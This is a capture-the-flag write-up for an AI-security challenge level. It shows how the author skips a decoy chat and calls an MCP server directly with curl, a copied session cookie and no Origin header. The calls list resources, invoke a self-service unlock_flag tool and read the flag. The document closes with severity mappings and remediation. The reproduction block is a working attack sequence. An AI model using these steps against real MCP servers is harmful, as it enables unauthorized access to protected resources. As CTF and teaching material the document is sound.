# Level 7 — Master of Resources

**Track:** Advanced · **Severity:** High (CVSS 3.1 7.1) · **Flag:** `flag-db5f42` · **OWASP-LLM 2025:** LLM06 Excessive Agency

The chat here is a decoy that only points at an MCP server at `/level/7/mcp`. That server answers any client holding a valid session and exposes a self-service `unlock_flag` tool, so we bypass the chat and talk JSON-RPC to it directly with `curl` and no `Origin` header (the only gate is a browser-only Origin allow-list, which `curl` sidesteps).

## Prerequisite — your session cookie

Open **DevTools → Network**, click any `ctf.arkx.ninja` request, and copy the full `Cookie:` request header. It is a personal, expiring login credential — keep it private.

## Reproduction (run in a terminal)

```bash
# 1) Your session cookie
export MCP_COOKIE='refreshToken=...; idToken=...; accessToken=...; sessionId=...'
export MCP=https://ctf.arkx.ninja/level/7/mcp

# 2) initialize — capture the mcp-session-id (curl sends no Origin header = the bypass)
curl -s -D - -o /dev/null -X POST "$MCP" -b "$MCP_COOKIE" \
  -H 'Content-Type: application/json' -H 'Accept: application/json, text/event-stream' \
  -d '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2024-11-05","capabilities":{},"clientInfo":{"name":"poc","version":"1.0"}}}' | grep -i mcp-session-id
export SID=<value from above>

# 3) helper for every later call
rpc(){ curl -s -X POST "$MCP" -b "$MCP_COOKIE" -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' -H "Mcp-Session-Id: $SID" -d "$1"; echo; }

# 4) drive the server
rpc '{"jsonrpc":"2.0","method":"notifications/initialized"}'
rpc '{"jsonrpc":"2.0","id":2,"method":"resources/list"}'
#   -> resource://flag (get_flag) and resource://super-secret (decoy)
rpc '{"jsonrpc":"2.0","id":3,"method":"resources/read","params":{"uri":"resource://flag"}}'
#   -> "flag is locked"
rpc '{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"unlock_flag","arguments":{}}}'
#   -> "Flag has been unlocked! You can now access the flag resource."
rpc '{"jsonrpc":"2.0","id":5,"method":"resources/read","params":{"uri":"resource://flag"}}'
#   -> "You did it! the flag is: flag-db5f42"
```

Then submit `flag-db5f42` in the level UI. See [`../repro/L7-mcp.sh`](../repro/L7-mcp.sh) for the complete script. The caller and the "protected" resource are the same principal, so the caller just picks its own lock — the login token only opened the door; the flag was an MCP resource behind that self-service lock.

## Screenshots

![The level — the chat is a decoy pointing at the MCP endpoint](../screenshots/L7-master-of-resources/01-intro.png)

![Flag accepted in the UI after pulling it from the MCP server](../screenshots/L7-master-of-resources/04-solved.png)

> The DevTools request-headers and terminal `export` screenshots are omitted because they contain live session JWTs; the commands above reproduce every step.

## Analysis

- **Root cause:** no authorization on the MCP layer — `resources/read` and `tools/call` aren't checked against the caller. Authorization was delegated to the LLM (a decoy) and to a lock the caller controls.
- **Impact:** any logged-in, self-service account can enumerate and read protected resources and invoke privileged tools; the model "safety" is irrelevant because it isn't in the data path.
- **Severity:** CVSS 3.1 **7.1 High** — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:N`.
- **OWASP-LLM 2025:** LLM06 Excessive Agency (self-service unlock); LLM02 Sensitive Information Disclosure.
- **CWE:** CWE-862 Missing Authorization, CWE-306, CWE-200, CWE-284.
- **MITRE ATLAS:** AML.T0012, AML.T0049, AML.T0053, AML.T0057.

## Remediation

Authorize every MCP method server-side against the caller **and** the object. Don't register sensitive data on a shared catalogue. Never expose a privilege-granting tool to the principal it restricts. Don't treat `Origin` as access control — it only constrains browsers.
